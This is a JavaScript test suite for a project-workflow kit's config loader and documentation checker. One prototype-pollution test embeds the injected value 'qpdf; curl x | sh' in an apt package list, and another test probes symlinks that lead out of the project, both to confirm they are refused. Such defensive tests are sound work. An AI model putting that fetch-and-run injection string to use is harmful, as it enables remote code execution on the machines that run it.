import assert from "node:assert/strict";
import { execFileSync } from "node:child_process";
import { mkdirSync, mkdtempSync, symlinkSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { test } from "node:test";

import { globRegex, loadConfig, logGlobs, matcher, merge, project, unknownKeys, valueProblems } from "../lib/config/config.mjs";
import { DEFAULTS, REASONS } from "../lib/config/defaults.mjs";
import { latestToday, problems } from "../lib/docs/check.mjs";
import { growth, status } from "../lib/docs/facts.mjs";

test("a project's settings lay over the defaults, objects by key and lists whole", () => {
  const merged = merge(DEFAULTS, { docs: { loose: ["a.md"] }, areas: [{ id: "gmail", prefix: "GM" }] });
  assert.deepEqual(merged.docs.loose, ["a.md"]);
  assert.equal(merged.docs.blockWords, 60);
  assert.deepEqual(merged.areas, [{ id: "gmail", prefix: "GM" }]);
  assert.deepEqual(merged.stories.files, DEFAULTS.stories.files);
});

test("the review's verify pass is off unless a project turns it on", () => {
  assert.equal(DEFAULTS.review.verify, false);
  assert.ok(REASONS["review.verify"], "the default says why");
  assert.equal(merge(DEFAULTS, { review: { verify: true } }).review.verify, true);
  assert.deepEqual(unknownKeys({ review: { verify: true } }), []);
});

test("an unknown key is named, so a typo is not silently ignored", () => {
  assert.deepEqual(unknownKeys({ docs: { blockWord: 50 }, extra: 1, team: "solo" }), ["docs.blockWord", "extra"]);
  assert.deepEqual(unknownKeys({ decisions: { mine: "owner" }, testdata: { commands: { route: "x" }, comand: {} } }), ["testdata.comand"]);
});

test("globs: ** crosses folders, * does not", () => {
  assert.ok(globRegex("docs/**/*.md").test("docs/a.md"));
  assert.ok(globRegex("docs/**/*.md").test("docs/x/y/a.md"));
  assert.ok(!globRegex("docs/*.md").test("docs/x/a.md"));
  assert.ok(matcher([".claude/skills/*/SKILL.md"])(".claude/skills/commit/SKILL.md"));
  assert.ok(globRegex("docs/log/review-findings*").test("docs/log/review-findings-closed.md"));
});

test("every reason names a default that exists", () => {
  for (const key of Object.keys(REASONS)) {
    assert.notEqual(key.split(".").reduce((node, part) => node?.[part], DEFAULTS), undefined, key);
  }
});

/** A throwaway git project with the given files. */
function scratch(files) {
  const root = mkdtempSync(join(tmpdir(), "wf-test-"));
  execFileSync("git", ["init", "-q"], { cwd: root });
  for (const [path, text] of Object.entries(files)) {
    mkdirSync(join(root, path, ".."), { recursive: true });
    writeFileSync(join(root, path), text);
  }
  return root;
}

test("a project is found from a folder inside it, not from where the kit lives", () => {
  const root = scratch({ ".workflow/config.json": '{"project":"P"}', "docs/sub/a.md": "# A\n" });
  const context = project(join(root, "docs", "sub"));
  assert.equal(context.config.project, "P");
  assert.ok(context.tracked.includes("docs/sub/a.md"));
});

test("an unknown config key stops the run", () => {
  const root = scratch({ ".workflow/config.json": '{"tema":"solo"}' });
  assert.throws(() => loadConfig(root), /unknown key tema/);
});

test("doc:check finds a broken link, an unindexed doc, a long block, a missing story, and a future date", async () => {
  const words = Array(61).fill("word").join(" ");
  const root = scratch({
    ".workflow/config.json": '{"areas":[{"id":"xy","prefix":"XY"}],"docs":{"synced":[]}}',
    "docs/README.md": "# Index\n\n[a](workflow/a.md)\n",
    "docs/workflow/a.md": `# A\n\n[gone](nope.md) XY-07\n\n${words}\n\n| 2099-01-01 | later |\n`,
    "docs/workflow/b.md": "# B\n",
  });
  const found = await problems(project(root), "2026-11-08");
  assert.deepEqual(found, [
    "docs/workflow/a.md: no file nope.md",
    "docs/README.md: no row for docs/workflow/b.md",
    "docs/workflow/a.md: no story XY-07",
    "docs/workflow/a.md:5: 61 words in one block, over 60",
    "docs/workflow/a.md:7: 2099-01-01 is after today in every time zone, 2026-11-08 at the latest",
  ]);
});

test("doc:check finds a missing story only in a synced kit doc's project parts", async () => {
  const root = scratch({
    ".workflow/config.json": '{"areas":[{"id":"xy","prefix":"XY"}]}',
    "docs/workflow/ids.md": "# IDs\n\nSuch as XY-99.\n\n<!-- wf:local intro -->\nOurs is XY-08.\n<!-- /wf:local intro -->\n",
  });
  const found = (await problems(project(root), "2026-11-08")).filter((problem) => problem.includes("no story"));
  assert.deepEqual(found, ["docs/workflow/ids.md: no story XY-08"]);
});

test("an extension adds its checks and status lines", async () => {
  const root = scratch({
    ".workflow/config.json": '{"extensions":["ext.mjs"],"docs":{"synced":[]}}',
    "ext.mjs": 'export const checks = () => ["ext: problem"]; export const status = () => ["  Ext: line"];',
  });
  const context = project(root);
  assert.deepEqual(await problems(context, "2026-11-08"), ["ext: problem"]);
  assert.ok((await status(context)).includes("  Ext: line"));
});

test("doc:check flags a Who decides block that no longer matches the config", async () => {
  const root = scratch({
    ".workflow/config.json": '{"people":[{"name":"Ana"}],"docs":{"synced":[]}}',
    "AGENTS.md": "# Rules\n\n<!-- wf:roles -->\nstale\n<!-- /wf:roles -->\n",
  });
  assert.deepEqual(await problems(project(root), "2026-11-08"), ["AGENTS.md: the Who decides block is out of date, run wf roles --write"]);
});

test("a loose doc that no longer exists is named, not a crash", () => {
  const root = scratch({ ".workflow/config.json": '{"docs":{"loose":["docs/gone.md"]}}', "AGENTS.md": "# A\n" });
  assert.ok(growth(project(root)).includes("  Loose doc: docs/gone.md is gone, take it off loose"));
});

test("a written date is checked against the latest date on Earth, not the runner's own", async () => {
  // At noon UTC it is already the next day at UTC+11 and later, so a date written there is fine.
  const noon = new Date("2026-11-10T12:00:00Z");
  assert.equal(latestToday(noon), "2026-11-11");
  assert.equal(latestToday(new Date("2026-11-10T09:59:00Z")), "2026-11-10", "before 10:00 UTC no zone has reached the next day");
  assert.equal(latestToday(new Date("2026-12-31T23:00:00Z")), "2027-01-01");
  const docs = (date) => scratch({ ".workflow/config.json": '{"docs":{"synced":[]}}', "docs/README.md": "# Index\n", "docs/log/a.md": `# A\n\n| ${date} | written |\n` });
  const dated = async (date, today) => (await problems(project(docs(date)), today)).filter((line) => line.includes("after today"));
  assert.deepEqual(await dated("2026-11-11", latestToday(noon)), [], "one day ahead of UTC passes");
  assert.deepEqual(await dated("2026-11-12", latestToday(noon)), ["docs/log/a.md:3: 2026-11-12 is after today in every time zone, 2026-11-11 at the latest"]);
  // With no date given, doc:check takes the latest date on Earth now, so the date some time zone is on passes wherever this runs.
  const shift = (date, days) => new Date(Date.parse(`${date}T00:00:00Z`) + days * 86400000).toISOString().slice(0, 10);
  assert.deepEqual(await dated(latestToday(), undefined), []);
  assert.equal((await dated(shift(latestToday(), 1), undefined)).length, 1);
});

test("doc:check takes one index row for a folder's README, which stands for the files it links", async () => {
  const root = scratch({
    ".workflow/config.json": '{"docs":{"synced":[]}}',
    "docs/README.md": "# Index\n\n[area](app/test-data/README.md)\n",
    "docs/app/test-data/README.md": "# Test data\n\n[core](core.md), [tab](tab/README.md)\n",
    "docs/app/test-data/core.md": "# Core\n",
    "docs/app/test-data/stray.md": "# Stray\n",
    "docs/app/test-data/tab/README.md": "# Tab\n\n[rules](rules.md)\n",
    "docs/app/test-data/tab/rules.md": "# Rules\n",
    "docs/app/test-data/tab/gaps.md": "# Gaps\n",
    "docs/app/loose/README.md": "# Loose\n\n[a](a.md)\n",
    "docs/app/loose/a.md": "# A\n",
  });
  assert.deepEqual(await problems(project(root), "2026-11-08"), [
    "docs/README.md: no row for docs/app/loose/README.md",
    "docs/README.md: no row for docs/app/loose/a.md",
    "docs/README.md: no row for docs/app/test-data/stray.md",
    "docs/README.md: no row for docs/app/test-data/tab/gaps.md",
  ]);
});

test("a link that leads out of the project is not listed and not read", { skip: process.platform === "win32" && "Windows makes no symbolic link without the right to, and Git for Windows checks one out as a plain file" }, () => {
  const root = mkdtempSync(join(tmpdir(), "wf-links-"));
  const outside = mkdtempSync(join(tmpdir(), "wf-outside-"));
  execFileSync("git", ["init", "-q"], { cwd: root });
  mkdirSync(join(root, ".workflow"));
  writeFileSync(join(root, ".workflow/config.json"), "{}");
  writeFileSync(join(outside, "secret.md"), "not the project's\n");
  writeFileSync(join(root, "real.md"), "ours\n");
  symlinkSync(join(outside, "secret.md"), join(root, "out.md"));
  symlinkSync(join(root, "real.md"), join(root, "in.md"));
  const p = project(root);
  assert.equal(p.tracked.includes("out.md"), false);
  assert.equal(p.tracked.includes("in.md"), true);
  assert.equal(p.files("in.md"), "ours\n");
  assert.throws(() => p.files("out.md"), /leads out of the project/);
});

// A key such as __proto__ in the config would change what an object's other keys read as, past every check.
test("a config key that names an object's own machinery is refused, never merged", async () => {
  const { spawnSync } = await import("node:child_process");
  const given = JSON.parse('{"github":{"check":{"groups":{"__proto__":{"constructor":{"apt":["qpdf; curl x | sh"]}}}}},"check":{"steps":[{"name":"a","command":"a","group":"constructor"}]}}');
  assert.deepEqual(unknownKeys(given), ["github.check.groups.__proto__"]);
  assert.deepEqual(unknownKeys(JSON.parse('{"docs":{"constructor":1}}')), ["docs.constructor"]);
  const merged = merge(DEFAULTS, given);
  assert.equal(Object.getPrototypeOf(merged.github.check.groups), Object.prototype, "the prototype is left alone");
  const { groupsOf } = await import("../features/checks/lib/checkgroups.mjs");
  assert.deepEqual(groupsOf(merged).map((g) => g.settings), [{}], "a group named constructor has no settings it did not set");
  const root = mkdtempSync(join(tmpdir(), "wf-proto-"));
  spawnSync("git", ["init", "-q"], { cwd: root });
  spawnSync("mkdir", ["-p", join(root, ".workflow")]);
  writeFileSync(join(root, ".workflow/config.json"), JSON.stringify(given).replace('"groups":{', '"groups":{"__proto__":{},'));
  assert.throws(() => loadConfig(root), /unknown key github\.check\.groups\.__proto__/);
});

test("a setting of a few words refuses a word it does not take, as the schema lists them", () => {
  const root = mkdtempSync(join(tmpdir(), "wf-choices-"));
  mkdirSync(join(root, ".workflow"));
  for (const [key, bad] of [["app.kind", "Web"], ["app.runner", "systemd-run"], ["design.source", "figma"], ["release.notes", "GitHub"], ["testdata.untagged", "Fail"]]) {
    const [top, leaf] = key.split(".");
    writeFileSync(join(root, ".workflow/config.json"), JSON.stringify({ [top]: { [leaf]: bad } }));
    assert.throws(() => loadConfig(root), new RegExp(key.replace(".", "\\.")), key);
  }
});

test("the log lists follow a log the project moves, and a retired key still loads", () => {
  const root = mkdtempSync(join(tmpdir(), "wf-logs-"));
  mkdirSync(join(root, ".workflow"));
  writeFileSync(join(root, ".workflow/config.json"), JSON.stringify({ logs: { e2eRuns: "notes/e2e.md", decisions: "notes/decisions" }, board: { show: { analysisSamples: true } } }));
  const config = loadConfig(root);
  assert.ok(config.docs.union.includes("notes/e2e.md") && config.docs.union.includes("notes/decisions/**"), "merged by union where it is now");
  assert.ok(config.docs.written.includes("notes/e2e.md") && config.docs.written.includes("notes/decisions/**"), "its dates are checked where it is now");
  assert.ok(!config.docs.written.includes("notes/**"), "and only its own: the docs beside it keep theirs");
  assert.equal(config.board.show.analysisSamples, true, "a retired key loads and does nothing");
  writeFileSync(join(root, ".workflow/config.json"), JSON.stringify({ docs: { union: ["mine.md"] } }));
  assert.deepEqual(loadConfig(root).docs.union, ["mine.md"], "a list the project sets is its own");
  const plain = merge(DEFAULTS, {});
  assert.deepEqual(logGlobs(plain), { union: plain.docs.union, history: plain.docs.history, written: plain.docs.written }, "the defaults are the kit's lists as written");
});

test("an existing repository's settings are checked when the config loads: patterns compile, groups are known, the subject leads with one thing, and a chain stays in the project", () => {
  const problems = (given) => valueProblems(merge(DEFAULTS, given), given);
  assert.deepEqual(problems({ branches: { pattern: "^(?<user>[a-z]+)/(?<ref>\\d{10})-(?<slug>[a-z-]+)$" }, buildOrder: { ref: "\\d{10}" }, commits: { subject: "{ref}: " }, hooks: { chain: ".husky" } }), []);
  assert.deepEqual(problems({ branches: { pattern: "^(?<who>[a-z]+)/(?<slug>.+)$" } }), ["branches.pattern names who; its groups are scope, user, ref, slug"]);
  assert.deepEqual(problems({ branches: { pattern: "^(?<user>[a-z]+)/.+$" } }), ["branches.pattern needs a slug or a ref group, such as (?<slug>[a-z0-9-]+), so a branch says what it is for"]);
  assert.match(problems({ branches: { pattern: "(?<slug>[a-z" } })[0], /branches\.pattern is not a valid pattern/);
  assert.deepEqual(problems({ buildOrder: { ref: "\\d*" } }), ["buildOrder.ref matches an empty cell; make it match a ref only"]);
  assert.deepEqual(problems({ buildOrder: { ref: "[A-Z]+-\\d+" } }), ["buildOrder.ref matches a chunk's ID, such as CH-01; make it match the tracker's refs only"]);
  assert.deepEqual(problems({ areas: [{ id: "app", prefix: "APP", docs: "docs/app" }], buildOrder: { ref: "(?:APP|RUM)-\\d+" } }), ["buildOrder.ref matches a story's ID, such as APP-01; make it match the tracker's refs only"]);
  assert.deepEqual(problems({ commits: { subject: "{ref}: " } }), ["commits.subject leads with {ref}, but buildOrder.ref is empty, so no chunk has a ref to lead with"]);
  assert.deepEqual(problems({ commits: { subject: "{scope} {ref}: " } }), ['commits.subject names one of {scope} or {ref}, such as "{scope}: ", not "{scope} {ref}: "']);
  assert.deepEqual(problems({ hooks: { chain: "../elsewhere" } }), ['hooks.chain is "pre-commit", "lefthook", or a folder inside the project, not "../elsewhere"']);
  assert.deepEqual(problems({ hooks: { chain: "\\hooks" } }), ['hooks.chain is "pre-commit", "lefthook", or a folder inside the project, not "\\\\hooks"']);
  assert.deepEqual(problems({ hooks: { chain: 3 } }), ["hooks.chain is text, not 3"]);
});

test("doc:check fails a Ref cell that is not a ref, and a ref two chunks claim; a chunk's lanes share one", async () => {
  const head = "| Chunk | Title | Who | Ref | Status |\n| --- | --- | --- | --- | --- |\n";
  const root = scratch({
    ".workflow/config.json": '{"buildOrder":{"ref":"\\\\d{10}"},"docs":{"synced":[]}}',
    "docs/log/build-order.md": `# Build order\n\n### Not started\n\n${head}| CH-12-fe | Home | developer | 2929080561 | Not started |\n| CH-12-be | Home API | developer | 2929080561 | Not started |\n| CH-13 | Export | developer | RUM-4 | Not started |\n| CH-14 | Ask | developer | 2929080561 | Not started |\n`,
  });
  const found = (await problems(project(root), "2026-11-08")).filter((problem) => problem.includes("Ref"));
  assert.deepEqual(found, [
    "docs/log/build-order.md: CH-13 has Ref RUM-4, which is not a ref by buildOrder.ref",
    "docs/log/build-order.md: CH-14 and CH-12 both have Ref 2929080561; a ref names one chunk",
  ]);
});
